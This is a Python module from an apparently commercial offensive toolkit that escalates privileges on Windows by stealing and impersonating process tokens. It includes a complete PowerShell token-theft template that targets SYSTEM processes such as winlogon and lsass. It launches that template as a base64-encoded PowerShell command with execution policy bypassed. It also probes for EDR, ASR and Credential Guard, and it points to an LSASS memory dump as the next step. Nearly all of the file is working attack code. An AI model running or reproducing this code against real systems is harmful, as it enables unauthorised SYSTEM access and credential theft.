"""
winxploit.modules.escalation.token.impersonation - Token Impersonation
=======================================================================

Enumerates available process tokens and impersonates a selected token
to execute commands under a different security context.

The module supports three impersonation targets:

- **system** -- Impersonate an NT AUTHORITY\\SYSTEM token from a
  SYSTEM-level process (e.g. ``winlogon.exe``, ``services.exe``).
- **admin**  -- Impersonate a token from a high-integrity process
  running under a local administrator account.
- **user**   -- Impersonate a token from a specific process identified
  by PID.

The impersonation is performed via named-pipe token stealing or
``DuplicateTokenEx`` + ``CreateProcessWithTokenW``.  The operator can
either target a specific PID or let the module auto-select the best
candidate.

Prerequisites:
    SeImpersonatePrivilege or SeDebugPrivilege should be present in
    the current token for cross-process token operations.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token
               Impersonation/Theft)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_asr_rules,
    check_credential_guard,
    check_edr_presence,
)
from winxploit.utils.locale import parse_tasklist, parse_whoami_priv

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_TOKEN_TARGETS = ["system", "admin", "user"]

# PowerShell token impersonation helper
_PS_IMPERSONATE_TEMPLATE = r"""
$ErrorActionPreference = 'Stop'

Add-Type @"
using System;
using System.Runtime.InteropServices;
using System.Security.Principal;

public class TokenHelper {{
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr hProc, uint access,
        out IntPtr hToken);

    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool DuplicateTokenEx(IntPtr hToken, uint access,
        IntPtr tokenAttr, int impLevel, int tokenType, out IntPtr phNew);

    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool CreateProcessWithTokenW(IntPtr hToken,
        uint logonFlags, string appName, string cmdLine, uint createFlags,
        IntPtr env, string curDir, byte[] si, out byte[] pi);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);

    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool ImpersonateLoggedOnUser(IntPtr hToken);

    [DllImport("advapi32.dll")]
    public static extern bool RevertToSelf();
}}
"@

$TOKEN_QUERY = 0x0008
$TOKEN_DUPLICATE = 0x0002
$TOKEN_IMPERSONATE = 0x0004
$TOKEN_ALL = 0xF01FF
$PROCESS_QUERY_INFORMATION = 0x0400
$SecurityImpersonation = 2
$TokenPrimary = 1

# Open target process
$hProc = [TokenHelper]::OpenProcess($PROCESS_QUERY_INFORMATION, $false, {target_pid})
if ($hProc -eq [IntPtr]::Zero) {{
    Write-Error "OpenProcess failed for PID {target_pid} (err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error()))"
    exit 1
}}

# Open process token
$hToken = [IntPtr]::Zero
$ok = [TokenHelper]::OpenProcessToken($hProc, ($TOKEN_DUPLICATE -bor $TOKEN_IMPERSONATE -bor $TOKEN_QUERY), [ref]$hToken)
if (-not $ok) {{
    Write-Error "OpenProcessToken failed (err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error()))"
    [TokenHelper]::CloseHandle($hProc)
    exit 1
}}

# Duplicate token
$hDup = [IntPtr]::Zero
$ok = [TokenHelper]::DuplicateTokenEx($hToken, $TOKEN_ALL, [IntPtr]::Zero,
    $SecurityImpersonation, $TokenPrimary, [ref]$hDup)
if (-not $ok) {{
    Write-Error "DuplicateTokenEx failed (err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error()))"
    [TokenHelper]::CloseHandle($hToken)
    [TokenHelper]::CloseHandle($hProc)
    exit 1
}}

# Impersonate
$ok = [TokenHelper]::ImpersonateLoggedOnUser($hDup)
if (-not $ok) {{
    Write-Error "ImpersonateLoggedOnUser failed"
    exit 1
}}

# Verify impersonation
$identity = [WindowsIdentity]::GetCurrent()
Write-Output "[+] Impersonating: $($identity.Name)"

# Execute command
{command_block}

# Revert
[TokenHelper]::RevertToSelf() | Out-Null
[TokenHelper]::CloseHandle($hDup) | Out-Null
[TokenHelper]::CloseHandle($hToken) | Out-Null
[TokenHelper]::CloseHandle($hProc) | Out-Null

Write-Output "[+] Reverted to original context"
"""


class TokenImpersonation(BaseModule):
    """Enumerate available process tokens and impersonate a selected
    token to execute commands under SYSTEM, administrator, or a
    specified user context.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/impersonation"
    description = (
        "Enumerate and impersonate process tokens to execute commands "
        "as SYSTEM, administrator, or a target user"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1134/001/",
        "https://github.com/gtworek/Priv2Admin",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens",
    ]
    mitre_attack = ["T1134.001"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeImpersonatePrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Process creation (PowerShell)",
        "OpenProcess + OpenProcessToken calls",
        "Token duplication and impersonation",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_TOKEN",
            description="Token type to impersonate",
            option_type=OptionType.ENUM,
            required=True,
            default="system",
            choices=_TOKEN_TARGETS,
        )
        self.register_option(
            name="TARGET_PID",
            description="Specific PID to steal token from (overrides TARGET_TOKEN)",
            option_type=OptionType.INTEGER,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with the impersonated token",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check that we have token impersonation capabilities."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            # Parse privileges using locale-aware parser
            privs = parse_whoami_priv(stdout)
            priv_map = {p.name: p for p in privs}

            imp_priv = priv_map.get("SeImpersonatePrivilege")
            dbg_priv = priv_map.get("SeDebugPrivilege")
            assign_priv = priv_map.get("SeAssignPrimaryTokenPrivilege")

            capabilities = []
            if imp_priv and imp_priv.enabled:
                capabilities.append("SeImpersonatePrivilege")
            if dbg_priv and dbg_priv.enabled:
                capabilities.append("SeDebugPrivilege")
            if assign_priv and assign_priv.enabled:
                capabilities.append("SeAssignPrimaryTokenPrivilege")

            if not capabilities:
                # Check if any are present but disabled
                disabled = []
                if imp_priv:
                    disabled.append("SeImpersonatePrivilege")
                if dbg_priv:
                    disabled.append("SeDebugPrivilege")
                if assign_priv:
                    disabled.append("SeAssignPrimaryTokenPrivilege")

                if disabled:
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.4,
                        details=(
                            f"Token privileges present but Disabled: "
                            f"{', '.join(disabled)}"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details="No impersonation-related privileges found",
                )

            # Enumerate available tokens
            self.get_option("TARGET_TOKEN")
            target_pid = self.get_option("TARGET_PID")

            if target_pid:
                details = (
                    f"Impersonation capabilities available "
                    f"({', '.join(capabilities)}). Target PID: {target_pid}"
                )
            else:
                # Check for available SYSTEM processes
                system_procs = await self._enumerate_system_processes(session)
                details = (
                    f"Impersonation capabilities available "
                    f"({', '.join(capabilities)}). "
                    f"Found {len(system_procs)} SYSTEM process(es)"
                )

            return CheckResult.likely_vulnerable(
                confidence=0.90,
                details=details,
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Enumerate tokens, impersonate a selected one, and execute a command."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []

        output_lines.append("=" * 70)
        output_lines.append("  Token Impersonation -- Privilege Escalation")
        output_lines.append("=" * 70)
        output_lines.append("")

        target_token = self.get_option("TARGET_TOKEN")
        target_pid = self.get_option("TARGET_PID")
        command = self.get_option("COMMAND")

        try:
            # Step 1: Enumerate current privileges
            output_lines.append("[*] Enumerating current token privileges ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            priv_list = parse_whoami_priv(stdout)
            enabled_privs = [p.name for p in priv_list if p.enabled]
            output_lines.append(
                f"[+] Enabled privileges: {', '.join(enabled_privs) or 'none'}"
            )
            output_lines.append("")

            # Step 2: Enumerate available tokens
            output_lines.append("[*] Enumerating process tokens ...")

            all_procs = await self._enumerate_all_processes(session)
            system_procs = await self._enumerate_system_processes(session)

            output_lines.append(
                f"[+] Total processes: {len(all_procs)}"
            )
            output_lines.append(
                f"[+] SYSTEM processes: {len(system_procs)}"
            )
            output_lines.append("")

            # Show SYSTEM processes
            if system_procs:
                output_lines.append("[*] Available SYSTEM tokens:")
                for proc in system_procs[:15]:
                    output_lines.append(
                        f"    PID {proc['pid']:>6}  {proc['name']}"
                    )
                if len(system_procs) > 15:
                    output_lines.append(
                        f"    ... and {len(system_procs) - 15} more"
                    )
                output_lines.append("")

            # Step 3: Select target PID
            if target_pid:
                selected_pid = target_pid
                output_lines.append(
                    f"[*] Using specified target PID: {selected_pid}"
                )
            else:
                selected_pid = self._select_target_pid(
                    system_procs, all_procs, target_token
                )
                if selected_pid is None:
                    return ModuleResult.failure(
                        error=(
                            f"No suitable process found for token target "
                            f"'{target_token}'"
                        ),
                        output="\n".join(output_lines),
                    )
                # Find the process name
                proc_name = "unknown"
                for p in system_procs + all_procs:
                    if p["pid"] == selected_pid:
                        proc_name = p["name"]
                        break
                output_lines.append(
                    f"[*] Selected target: {proc_name} (PID {selected_pid})"
                )

            output_lines.append(f"[*] Command to execute: {command}")
            output_lines.append("")

            # Step 4: Perform impersonation
            output_lines.append("[*] Performing token impersonation ...")
            imp_result = await self._impersonate_and_execute(
                session, selected_pid, command
            )

            if not imp_result["success"]:
                return ModuleResult.failure(
                    error=f"Impersonation failed: {imp_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] {imp_result['details']}")
            if imp_result.get("output"):
                output_lines.append("")
                output_lines.append("[+] Command output:")
                for line in imp_result["output"].splitlines():
                    output_lines.append(f"    {line}")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"TokenImpersonation execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  IMPERSONATION COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target_token": target_token,
                "target_pid": selected_pid,
                "command": command,
                "enabled_privileges": enabled_privs,
                "system_process_count": len(system_procs),
                "impersonation_result": imp_result,
                "token_info": {
                    "selected_pid": selected_pid,
                    "target_type": target_token,
                    "available_system_tokens": len(system_procs),
                    "impersonated_context": imp_result.get("impersonated_as", ""),
                },
            },
            mitre_techniques_used=["T1134.001"],
            next_recommended=[
                "harvest/lsass/minidump",
                "escalation/token/sedebug",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR, ASR rules, and credential protections that may
        interfere with token impersonation."""
        warnings: list[str] = []

        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)} -- "
                    "token impersonation and process token access are "
                    "heavily monitored and may trigger alerts"
                )
        except Exception as exc:
            logger.debug("EDR pre-flight check failed: %s", exc)

        try:
            enforcing, audit = await check_asr_rules(session)
            injection_asr = "56a863a9-875e-4185-98a7-b882c64b5ce5"
            if injection_asr in enforcing:
                warnings.append(
                    f"ASR rule BLOCKING: {enforcing[injection_asr]} -- "
                    "this may prevent token operations on protected processes"
                )
            elif injection_asr in audit:
                warnings.append(
                    f"ASR rule in AUDIT mode: {audit[injection_asr]} -- "
                    "operations may succeed but will generate alerts"
                )
        except Exception as exc:
            logger.debug("ASR pre-flight check failed: %s", exc)

        try:
            cred_guard, lsa_ppl = await check_credential_guard(session)
            if cred_guard:
                warnings.append(
                    "Credential Guard is ACTIVE -- impersonated tokens "
                    "may have reduced credential access"
                )
            if lsa_ppl:
                warnings.append(
                    "LSA PPL (RunAsPPL) is ACTIVE -- token access to "
                    "lsass.exe will be restricted"
                )
        except Exception as exc:
            logger.debug("Credential Guard pre-flight check failed: %s", exc)

        return warnings

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _enumerate_system_processes(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Return a list of ``{name, pid}`` for SYSTEM processes.

        Uses WMI to query well-known SYSTEM process names.  This is
        locale-independent (unlike ``tasklist /fi "USERNAME eq ..."``
        which only works on English Windows).
        """
        stdout, _, rc = await self._exec(
            session,
            'wmic process where "'
            "Name='winlogon.exe' or Name='lsass.exe' or "
            "Name='services.exe' or Name='csrss.exe' or "
            "Name='smss.exe' or Name='svchost.exe'"
            '" get Name,ProcessId /format:csv',
        )
        processes: list[dict[str, Any]] = []
        if rc != 0 or not stdout:
            return await self._enumerate_system_processes_fallback(session)

        for line in stdout.splitlines():
            line = line.strip()
            if not line or line.lower().startswith("node"):
                continue
            parts = line.split(",")
            if len(parts) >= 3:
                try:
                    name = parts[1].strip()
                    pid = int(parts[2].strip())
                    if name and pid > 0:
                        processes.append({"name": name, "pid": pid})
                except (ValueError, IndexError):
                    continue

        return processes or await self._enumerate_system_processes_fallback(session)

    async def _enumerate_system_processes_fallback(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Fallback SYSTEM process enumeration using tasklist + locale-aware
        parsing.  Filters by well-known SYSTEM process names."""
        stdout, _, rc = await self._exec(
            session, "tasklist /fo csv /nh"
        )
        if rc != 0 or not stdout:
            return []

        system_names = {
            "system", "smss.exe", "csrss.exe", "wininit.exe",
            "services.exe", "lsass.exe", "winlogon.exe", "svchost.exe",
            "lsm.exe", "spoolsv.exe",
        }
        processes: list[dict[str, Any]] = []
        all_procs = parse_tasklist(stdout)
        for proc in all_procs:
            if proc["name"].lower() in system_names:
                processes.append({
                    "name": proc["name"],
                    "pid": proc["pid"],
                })

        return processes

    async def _enumerate_all_processes(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Return a list of ``{name, pid}`` for all processes."""
        stdout, _, rc = await self._exec(
            session, "tasklist /fo csv /nh"
        )
        if rc != 0 or not stdout:
            return []

        return [
            {"name": proc["name"], "pid": proc["pid"]}
            for proc in parse_tasklist(stdout)
        ]

    @staticmethod
    def _select_target_pid(
        system_procs: list[dict[str, Any]],
        all_procs: list[dict[str, Any]],
        target_token: str,
    ) -> int | None:
        """Auto-select the best PID for the given token target type."""
        if target_token == "system":
            # Prefer winlogon.exe, then services.exe, then lsass.exe
            preferred = ["winlogon.exe", "services.exe", "lsass.exe"]
            for name in preferred:
                for proc in system_procs:
                    if proc["name"].lower() == name:
                        return proc["pid"]
            # Fall back to first SYSTEM process
            if system_procs:
                return system_procs[0]["pid"]

        elif target_token == "admin":
            # Prefer processes that typically run elevated (admin context).
            # explorer.exe is NOT necessarily elevated; prefer known
            # elevated process names first.
            elevated_names = [
                "mmc.exe", "dllhost.exe", "taskmgr.exe",
                "setup.exe", "msiexec.exe", "consent.exe",
            ]
            system_pids = {p["pid"] for p in system_procs}
            for name in elevated_names:
                for proc in all_procs:
                    if (
                        proc["name"].lower() == name
                        and proc["pid"] not in system_pids
                        and proc["pid"] > 4
                    ):
                        return proc["pid"]
            # Fall back to explorer.exe (common interactive process)
            for proc in all_procs:
                if (
                    proc["name"].lower() == "explorer.exe"
                    and proc["pid"] not in system_pids
                ):
                    return proc["pid"]
            # Fall back to any non-system process
            for proc in all_procs:
                if proc["pid"] not in system_pids and proc["pid"] > 4:
                    return proc["pid"]

        elif target_token == "user":
            # Return first non-system, non-idle process
            system_pids = {p["pid"] for p in system_procs}
            for proc in all_procs:
                if proc["pid"] not in system_pids and proc["pid"] > 4:
                    return proc["pid"]

        return None

    async def _impersonate_and_execute(
        self,
        session: Any,
        target_pid: int,
        command: str,
    ) -> dict[str, Any]:
        """Perform token impersonation and execute the command."""
        safe_command = command.replace("'", "''")

        command_block = (
            f"$output = & cmd.exe /c '{safe_command}' 2>&1\n"
            f"Write-Output \"[+] Command output:`n$output\""
        )

        ps_script = _PS_IMPERSONATE_TEMPLATE.format(
            target_pid=target_pid,
            command_block=command_block,
        )

        import base64
        encoded = base64.b64encode(
            ps_script.encode("utf-16-le")
        ).decode("ascii")

        stdout, stderr, rc = await self._exec(
            session,
            f"powershell.exe -NoProfile -NonInteractive "
            f"-ExecutionPolicy Bypass -EncodedCommand {encoded}",
        )

        if rc != 0:
            return {
                "success": False,
                "error": stderr.strip() or stdout.strip() or f"Exit code {rc}",
                "details": "",
                "output": stdout,
            }

        # Parse impersonated identity from output
        impersonated_as = ""
        imp_match = re.search(r"Impersonating:\s*(.+)", stdout)
        if imp_match:
            impersonated_as = imp_match.group(1).strip()

        # Extract command output
        cmd_output = ""
        out_match = re.search(
            r"Command output:\s*\n?(.*?)(?:\[\+\] Reverted|\Z)",
            stdout,
            re.DOTALL,
        )
        if out_match:
            cmd_output = out_match.group(1).strip()

        return {
            "success": True,
            "details": (
                f"Token impersonated from PID {target_pid}"
                + (f" as {impersonated_as}" if impersonated_as else "")
            ),
            "impersonated_as": impersonated_as,
            "output": cmd_output or stdout.strip(),
            "error": "",
        }
